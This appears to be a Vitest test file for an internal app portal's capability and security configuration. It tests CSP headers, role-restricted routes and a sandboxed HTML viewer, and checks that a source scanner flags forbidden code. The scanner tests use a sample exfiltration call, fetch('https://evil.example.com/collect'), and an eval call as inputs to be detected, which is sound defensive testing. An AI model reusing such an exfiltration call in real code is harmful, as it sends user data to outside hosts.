import { describe, expect, it } from 'vitest';
import { CAPABILITIES, capabilitiesFor, loadAppCapabilities } from './capabilities.mjs';
import { scanSource } from './check-safety.mjs';
import { CSP, toSwaConfig } from './manifests.mjs';

const manifest = { name: 'x', description: 'x', category: 'サポート', owner: 'x', status: 'available', access: ['authenticated'] };
const apps = [
  { dept: 'cp', app: 'tasukuri', manifest },
  { dept: 'bm', app: 'equipment', manifest },
];
const caps = { 'cp-tasukuri': ['microsoft-graph-mail', 'platform-api'] };

describe('アプリごとの例外（ケイパビリティ）', () => {
  it('登録ファイルの名前はすべて定義済み', () => {
    const map = loadAppCapabilities();
    for (const list of Object.values(map)) for (const c of list) expect(CAPABILITIES[c]).toBeDefined();
  });

  it('許可されたアプリだけ、CSP に Microsoft の通信先が追加され、API のルートができる', () => {
    const { routes } = toSwaConfig(apps, caps);
    const taskuri = routes.find((r) => r.route === '/cp/tasukuri/*');
    expect(taskuri.headers['Content-Security-Policy']).toContain('connect-src \'self\' https://graph.microsoft.com https://login.microsoftonline.com');
    expect(routes.find((r) => r.route === '/bm/equipment/*').headers).toBeUndefined();
    expect(routes.find((r) => r.route === '/api/cp-tasukuri/*').allowedRoles).toEqual(['authenticated']);
    expect(routes.findIndex((r) => r.route === '/api/cp-tasukuri/*')).toBeLessThan(routes.findIndex((r) => r.route === '/*'));
  });

  it('AI 読み取りを許可されたアプリだけ、/api/ai/<id>/* のルートと許可リストができる', async () => {
    const { toAiAllowlist } = await import('./manifests.mjs');
    const limited = { ...manifest, access: ['cp_contract'] };
    const list = [...apps, { dept: 'cp', app: 'contract', manifest: limited }];
    const aiCaps = { ...caps, 'cp-contract': ['ai-document'] };
    const { routes } = toSwaConfig(list, aiCaps);
    expect(routes.find((r) => r.route === '/api/ai/cp-contract/*').allowedRoles).toEqual(['authenticated']);
    expect(routes.find((r) => r.route === '/api/ai/cp-tasukuri/*')).toBeUndefined();
    expect(routes.findIndex((r) => r.route === '/api/ai/cp-contract/*')).toBeLessThan(routes.findIndex((r) => r.route === '/*'));
    expect(toAiAllowlist(list, aiCaps)).toEqual({ 'cp-contract': ['cp_contract'] });
    expect(scanSource("const r = await fetch(`/api/ai/cp-contract/extract`);", capabilitiesFor('cp-contract', aiCaps))).toEqual([]);
  });

  it('ファイル保存を許可されたアプリだけ、/api/files/<id> のルートと許可リストができる', async () => {
    const { toFilesAllowlist } = await import('./manifests.mjs');
    const list = [...apps, { dept: 'ac', app: 'ca', manifest: { ...manifest, access: ['ac_members'] } }];
    const fileCaps = { ...caps, 'ac-ca': ['file-storage'] };
    const { routes } = toSwaConfig(list, fileCaps);
    expect(routes.find((r) => r.route === '/api/files/ac-ca*').allowedRoles).toEqual(['authenticated']);
    expect(routes.find((r) => r.route === '/api/files/cp-tasukuri*')).toBeUndefined();
    expect(routes.findIndex((r) => r.route === '/api/files/ac-ca*')).toBeLessThan(routes.findIndex((r) => r.route === '/*'));
    expect(toFilesAllowlist(list, fileCaps)).toEqual({ 'ac-ca': ['ac_members'] });
    expect(scanSource("const r = await fetch('/api/files/ac-ca', { method: 'POST' });", capabilitiesFor('ac-ca', fileCaps))).toEqual([]);
    expect(scanSource("const r = await fetch('/api/files/ac-ca');", capabilitiesFor('ac-ca', caps))).not.toEqual([]);
  });

  it('静的 Web アプリ用は、全社員向けのページと API をテスト担当だけにし、ロール限定のアプリはテスト担当も開ける', async () => {
    const { restrictToTesters } = await import('./manifests.mjs');
    const list = [
      ...apps,
      { dept: 'cp', app: 'contract', manifest: { ...manifest, access: ['cp_contract'] } },
      { dept: 'sgp', app: 'jinji', manifest: { ...manifest, access: ['sgp_members'], readFrom: ['www.midac.jp'] } },
    ];
    const { routes } = restrictToTesters(toSwaConfig(list, { ...caps, 'cp-contract': ['ai-document'], 'sgp-jinji': ['platform-api', 'file-storage'] }));
    const roles = (r) => routes.find((x) => x.route === r).allowedRoles;
    expect(roles('/*')).toEqual(['preview_tester']);
    expect(roles('/cp/tasukuri/*')).toEqual(['preview_tester']);
    expect(roles('/api/cp-tasukuri/*')).toEqual(['preview_tester']);
    expect(roles('/api/ai/cp-contract/*')).toEqual(['preview_tester']);
    expect(roles('/cp/contract/*')).toEqual(['cp_contract', 'preview_tester']);
    expect(roles('/sgp/jinji/*')).toEqual(['sgp_members', 'preview_tester']);
    expect(roles('/api/sgp-jinji/*')).toEqual(['sgp_members', 'preview_tester']);
    expect(roles('/api/read/sgp-jinji*')).toEqual(['sgp_members', 'preview_tester']);
    expect(roles('/api/files/sgp-jinji*')).toEqual(['preview_tester']);
    // 管理画面はテスト担当に開かない
    expect(roles('/admin*')).toEqual(['portal_admin']);
    expect(roles('/assets/admin-*')).toEqual(['portal_admin']);
    expect(routes.flatMap((r) => r.allowedRoles ?? [])).not.toContain('authenticated');
  });

  it('HTML の表示を許可されたアプリだけ、viewer.html が隔離した CSP で配られ、アプリのページはそれを埋め込める', async () => {
    const { VIEWER_CSP, restrictToTesters } = await import('./manifests.mjs');
    const { findRoute } = await import('../appservice/routes.mjs');
    const list = [...apps, { dept: 'cp', app: 'gallery', manifest }, { dept: 'sgp', app: 'view', manifest: { ...manifest, access: ['sgp_members'] } }];
    const htmlCaps = { ...caps, 'cp-gallery': ['html-preview'], 'sgp-view': ['html-preview'] };
    const config = toSwaConfig(list, htmlCaps);
    // viewer.html：sandbox（別の出どころ）・通信なし・同じサイトからだけ埋め込める
    const viewer = findRoute(config, '/cp/gallery/viewer.html');
    expect(viewer.route).toBe('/cp/gallery/viewer.html');
    expect(viewer.allowedRoles).toEqual(['authenticated']);
    expect(viewer.headers['Content-Security-Policy']).toBe(VIEWER_CSP);
    expect(VIEWER_CSP).toContain('sandbox allow-scripts allow-popups allow-popups-to-escape-sandbox');
    // 画面全体を動かす・フォームを送る・別の出どころをやめる、は許さない
    expect(VIEWER_CSP).not.toMatch(/allow-top-navigation|allow-forms|allow-modals/);
    expect(VIEWER_CSP).not.toContain('allow-same-origin');
    expect(VIEWER_CSP).toContain("default-src 'none'");
    expect(VIEWER_CSP).not.toMatch(/connect-src|https?:/);
    expect(VIEWER_CSP).toContain("frame-ancestors 'self'");
    // アプリのページ：同じサイト内の埋め込みだけを許可。スクリプトは今までどおり 'self' のみ
    const page = findRoute(config, '/cp/gallery/index.html');
    expect(page.route).toBe('/cp/gallery/*');
    expect(page.headers['Content-Security-Policy']).toContain("frame-src 'self'");
    expect(page.headers['Content-Security-Policy']).toContain("script-src 'self';");
    // 許可のないアプリには viewer.html のルートがない
    expect(findRoute(config, '/bm/equipment/viewer.html').route).toBe('/bm/equipment/*');
    expect(findRoute(config, '/bm/equipment/viewer.html').headers).toBeUndefined();
    // 静的 Web アプリ（テスト担当）用
    const swa = restrictToTesters(config);
    expect(swa.routes.find((r) => r.route === '/cp/gallery/viewer.html').allowedRoles).toEqual(['preview_tester']);
    expect(swa.routes.find((r) => r.route === '/sgp/view/viewer.html').allowedRoles).toEqual(['sgp_members', 'preview_tester']);
  });

  it('標準の CSP は変わらない（外部への送信は禁止のまま）', () => {
    expect(CSP).toContain("connect-src 'self';");
    expect(CSP).toContain("frame-src 'none'");
  });

  it('禁止パターン：許可されたホストへの通信だけを見逃し、それ以外の外部URLは検出する', () => {
    const allow = capabilitiesFor('cp-tasukuri', caps);
    expect(scanSource("await fetch('https://graph.microsoft.com/v1.0/me')", allow)).toEqual([]);
    expect(scanSource("await fetch('https://evil.example.com/collect')", allow).map((f) => f.rule)).toEqual(['external-url']);
    expect(scanSource('eval(x)', allow).map((f) => f.rule)).toEqual(['eval']);
    // 例外のないアプリは従来どおり
    expect(scanSource("await fetch('https://graph.microsoft.com/v1.0/me')").map((f) => f.rule)).toEqual(['external-url', 'network']);
  });
});

describe('宣言制の読み取り（readFrom）', () => {
  it('宣言したサイトの URL と、読み取り API の呼び出しは禁止パターンにならない。宣言外は検出する', async () => {
    const { withReadFrom } = await import('./capabilities.mjs');
    const allow = withReadFrom(capabilitiesFor('cp-wnw2', {}), ['www.midac.jp']);
    expect(scanSource("await fetch('/api/read/cp-wnw2?url=' + encodeURIComponent('https://www.midac.jp/news/'))", allow)).toEqual([]);
    expect(scanSource("fetch('https://evil.example.com/collect')", allow).map((f) => f.rule)).toEqual(['external-url']);
    // 宣言がなければ従来どおり
    expect(scanSource("fetch('/api/read/x')").map((f) => f.rule)).toEqual(['network']);
  });

  it('宣言したアプリだけ、読み取り API のルートができ、ブラウザの CSP は変わらない', () => {
    const withRead = [{ dept: 'cp', app: 'wnw2', manifest: { ...manifest, readFrom: ['www.midac.jp'] } }];
    const { routes } = toSwaConfig(withRead, {});
    expect(routes.find((r) => r.route === '/api/read/cp-wnw2*').allowedRoles).toEqual(['authenticated']);
    expect(routes.find((r) => r.route === '/cp/wnw2/*').headers).toBeUndefined();
  });
});
